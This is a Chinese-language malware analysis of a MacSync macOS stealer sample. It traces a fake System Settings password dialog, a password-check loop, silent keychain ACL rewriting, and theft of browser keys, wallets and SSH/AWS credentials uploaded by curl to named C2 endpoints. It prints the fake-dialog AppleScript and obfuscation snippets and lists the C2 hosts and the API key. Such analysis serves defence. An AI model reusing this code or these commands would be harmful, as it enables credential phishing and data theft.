# [sample] MacSync（d8ecaaa0）AppleScriptObjC 直调 AppKit 原生绘图密码框与无提示钥匙串 ACL 篡改样本剖析

* **攻击类型**：密码框诱导（`macOS` `AppleScriptObjC` 桥接 `AppKit` 原生 `NSAlert` + `NSSecureTextField` 假系统设置密码弹窗 + 钥匙串 ACL 静默改写窃密）
* **活跃时间与地区**：2025–2026 年活跃（2026 年 12 月 6 日分析归档）· 面向全球 `macOS` 桌面端用户（原始档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacSync`
  * **载体与文件名**：明文 AppleScript（`d8ecaaa0_d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216.applescript`，体积 `87,485` 字节，外层归档 `archive_sha256`: `0550fdb9e6ba8f670a30306494dd347faf38d9790c911c55b7ce0919921b542d`）
  * **代码签名**：无签名纯文本脚本（由系统 `osascript` / 脚本宿主解释执行）
  * **C2 与遥测端点**：`http://seohumanoid.com/gate`、`http://seohumanoid.com/pipeline/event`
  * **硬编码认证凭据**：`Api-Key: 5190ef1733183a0dc63fb623357f56d6`、`buildtxd=42403afd2906a8f3062e3ddb19b28572d88db9ae74b147319383bd280c6bec0a`
  * **本地暂存产物**：`/tmp/osalogging.zip`、`/tmp/kcacl-<pid>.rb`、`/tmp/dyntrace.txt`
  * **SHA-256 哈希**：`d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_d8ecaaa0459d_d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_d8ecaaa0459d85b8.applescript`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：脚本载体投递与系统框架桥接伪装

* **行为序列与强迫交互**：
  1. 攻击者投递经过扩展演进的 `87.5 KB` 明文 `.applescript` 载荷，无需编译 `Mach-O` 二进制，避开二进制签名与公证体系拦截。
  2. 脚本首部显式声明 `use AppleScript version "2.4"`、`use framework "Foundation"` 与 `use framework "AppKit"`，通过 `AppleScriptObjC` 直接调用系统原生 Cocoa 界面库，放弃传统的 `display dialog` 语法以绕过基础文本关键字监测。
  3. 弹窗进程初始化时调用 `NSApplicationActivationPolicyAccessory` 隐藏 Dock 图标并执行 `activateIgnoringOtherApps:true`，确保窗口强制抢占当前焦点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段外层诱饵页面话术（在野同类投递多借终端修复命令或辅助工具安装流程触发 `osascript` 执行）。

![阶段 1 实景（同家族/同序列参考）：借助终端命令行或开发者辅助工具引导拉起本地系统密码弹窗的典型前端场景](../../../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：动态图标窃取与 `NSAlert` 假系统设置模态框生成

* **行为序列与强迫交互**：
  1. 进入 `getpwd()` 流程后，脚本并未在源码中明文写死提示文本，而是利用 `fromCodes(...)` 将 ASCII 编码数组动态解码为标题 `"System Preferences"` 与正文 `"You should update the settings to launch the application."`。
  2. 脚本依次探测本机 `/System/Applications/System Settings.app`、`/Applications/System Settings.app` 等系统设置应用路径，通过 `NSWorkspace`'s `iconForFile:` 提取官方原生设置图标（若探测失败则回退到系统符号 `"gearshape"`）并缩放为 `64×64` 像素嵌入 `NSAlert`。
  3. 对话框内嵌 `280×24` 像素的 `NSSecureTextField` 密文输入框，显式关闭自动补全、拼写检查与文本替换功能（`setAutomaticTextCompletionEnabled:false` 等），设置窗口层级为 `NSFloatingWindowLevel` 置顶悬浮，且**仅添加单一按钮 `"Continue"`**（不设取消按钮）。
* **真实诱骗原话 / 界面文案**：

> **【AppKit 原生 `NSAlert` 假系统设置模态框文案（由 `fromCodes` 解码）】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"You should update the settings to launch the application."`（您应更新设置以启动该应用程序。）
> * 唯一按钮：`"Continue"`（继续）

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：`AppleScriptObjC` 直接调用 `NSAlert` + `NSSecureTextField` 并在 Dock 隐藏图标，窃取本机 `System Settings.app` 真实齿轮图标绘制无取消按钮单出口假密码框](../../../../assets/samples/macos/d8ecaaa0459d_sequoia_ai_step1.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误测试口令 `wrong123` 并回车后，混淆拼接的 `dscl . authonly` 校验失败立即在 `0ms` 原位清空并重弹同款 `NSAlert` 假密码框](../../../../assets/samples/macos/d8ecaaa0459d_sequoia_ai_step2.png)

![阶段 2 实景 3（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：尝试按 `Esc` 键拒绝退出后，因单按钮 `NSAlert` 剥离取消出口且处于 `NSFloatingWindowLevel` 置顶悬浮循环，弹窗无法关闭持续阻断](../../../../assets/samples/macos/d8ecaaa0459d_sequoia_ai_step3.png)

#### 阶段 3：`dscl` 本地口令死循环校验与无限重弹施压

* **行为序列与强迫交互**：
  1. 受害者点击 `"Continue"` 后，脚本从 `NSSecureTextField` 读取口令并调起隐藏拼接后的 shell 命令 `dscl . authonly <username> <password_entered>`（源码中拆分为 `"d" & "scl" & " . " & "auth" & "only "` 混淆关键字）在 `3` 秒超时内向本地目录服务核验密码真伪。
  2. 整个 `askPass(ttl, msg)` 调用嵌套在 `repeat` 无限循环中：若用户输入空密码或假密码导致 `dscl` 校验失败，窗口立即在原位重弹，直至拿到真实的 macOS 开机登录密码并将其写入暂存目录的 `Password` 文件。
* **真实诱骗原话 / 界面文案**：复弹阶段仍沿用上述 `"System Preferences"` 与 `"You should update the settings to launch the application."` 文案持续阻断操作。

#### 阶段 4：无提示钥匙串 ACL 改写、全量窃密与分阶段外传掩护

* **行为序列与强迫交互**：
  1. 获得真实登录口令后，`authorizeKeychain()` 调用 `security unlock-keychain -p <password> ~/Library/Keychains/login.keychain-db` 解锁默认钥匙串；同时 `openGenericPasswordAcl()` 释放内嵌的 Base64 编码 Ruby Fiddle 脚本至 `/tmp/kcacl-<pid>.rb`，动态加载 `Security.framework` 私有/底层函数 `SecKeychainItemSetAccessWithPassword`，在**不触发系统二次授权弹窗**（脚本注释注明 `Apple: "it will not prompt the user."`）的情况下修改敏感通用密码条目的访问控制列表（ACL），随后通过 `security find-generic-password -w -s` 静默提取 Chrome、Brave、Edge、Vivaldi、Opera、Arc、Yandex 等 13 种浏览器配置对应的 `Safe Storage` 密钥。
  2. 脚本按路径侦察 `Chromium` 系浏览器、`Firefox`、`NativeMessagingHosts` 扩展目录及 `Exodus`、`Ledger Live`、`Ledger Wallet`、`Wasabi` 等钱包目录，并复制 `~/Library/Keychains/*.keychain-db`、`~/.ssh`、`~/.aws`、`~/.kube` 与 `lsappinfo`/`ps ax` 进程信息。
  3. 窃密产物压缩为 `/tmp/osalogging.zip`，通过 `curl -X POST` 携带 `X-Pipeline-Session` 与 `Api-Key` 上传至 `http://seohumanoid.com/gate`，并全程向 `http://seohumanoid.com/pipeline/event` 上报 `key_at`、`part2`、`retry_wait`、`complete` 与 `trace` 等执行遥测事件，最后清理 `/tmp/osalogging.zip`、`/tmp/kcacl-*.rb` 等大量临时痕迹。在同序列收尾模式中，恶意包常伪造「应用已损坏」报错促使受害者自行清理镜像。
* **真实诱骗原话 / 界面文案**：原文未披露本样本独立的结尾报错文案（下图为同序列常见伪损坏报错尾窗实景参考）。

![阶段 4 实景（同家族/同序列参考）：窃密结束后常见的伪造「应用已损坏建议推出映像」报错尾窗，用于掩盖后台窃密事实](../../../../assets/samples/macos/ref_lab_objsee_fake_damaged_alert.png)

---

### 真实样本静态逆向与代码对抗特征

1. **AppleScriptObjC 直调 `NSAlert` + `NSSecureTextField`（实测源码第 596–656 行）**：
   ```applescript
   on askPass(ttl, msg)
       set NSApp to current application's NSApplication's sharedApplication()
       NSApp's setActivationPolicy:(current application's NSApplicationActivationPolicyAccessory)
       NSApp's activateIgnoringOtherApps:true
       set alert to current application's NSAlert's alloc()'s init()
       alert's setMessageText:ttl
       alert's setInformativeText:msg
       alert's addButtonWithTitle:"Continue"
       ...
       set box to current application's NSSecureTextField's alloc()'s initWithFrame:(current application's NSMakeRect(0, 0, 280, 24))
       box's setContentType:(current application's NSTextContentTypeOneTimeCode)
       box's setAutomaticTextCompletionEnabled:false
       alert's setAccessoryView:box
       set w to alert's |window|()
       w's setLevel:(current application's NSFloatingWindowLevel)
       alert's runModal()
       return box's stringValue() as text
   end askPass
   ```
   通过原生 `AppKit` 控件渲染对话框并利用 `NSWorkspace.iconForFile:` 借用 `System Settings.app` 真实图标，在视觉上高度拟真且规避针对 `osascript display dialog` 的静态或行为关键字规则。

2. **ASCII 字符数组解码与命令拼接混淆（实测源码第 658–677 行、741–742 行）**：
   ```applescript
   set ttl to fromCodes({83, 121, 115, 116, 101, 109, 32, 80, 114, 101, 102, 101, 114, 101, 110, 99, 101, 115})
   set msg to fromCodes({89, 111, 117, 32, 115, 104, 111, 117, 108, 100, 32, 117, 112, 100, 97, 116, 101, 32, 116, 104, 101, 32, 115, 101, 116, 116, 105, 110, 103, 115, 32, 116, 111, 32, 108, 97, 117, 110, 99, 104, 32, 116, 104, 101, 32, 97, 112, 112, 108, 105, 99, 97, 116, 105, 111, 110, 46})
   ```
   同时将 `"dscl . authonly "` 拆分为五段字符串拼接，避免在静态源码中直接暴露明文字符串。

3. **内嵌 Ruby Fiddle 调用 `SecKeychainItemSetAccessWithPassword` 静默改写钥匙串 ACL（实测第 1030–1047 行）**：
   内嵌 Base64 脚本加载 `/System/Library/Frameworks/Security.framework/Security` 并绑定 `SecKeychainItemSetAccessWithPassword`，在获取用户密码后直接剥离敏感 `Safe Storage` 项的弹窗提示位（`prompt & ~1`），实现后续 `security find-generic-password` 免交互静默导出密钥。

4. **双端点外传与 Pipeline 遥测追踪（实测第 1517–1694 行）**：
   使用 `http://seohumanoid.com/gate` 接收 `/tmp/osalogging.zip` 数据包，并向 `http://seohumanoid.com/pipeline/event` 持续回传分阶段耗时与状态日志（`stage=key_at`、`stage=part2`、`stage=complete`、`stage=trace`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据 MalwareBazaar 收录在野实样静态逆向生成，相关事件背景见同目录下 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
* **真实下载样本**：
  * SHA-256：`d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216`（归档 SHA-256：`0550fdb9e6ba8f670a30306494dd347faf38d9790c911c55b7ce0919921b542d`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_d8ecaaa0459d_d8ecaaa0459d85b89ae894bce6079eb49ba3baf235c72634b8a54bc80919d216.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_d8ecaaa0459d85b8.applescript`
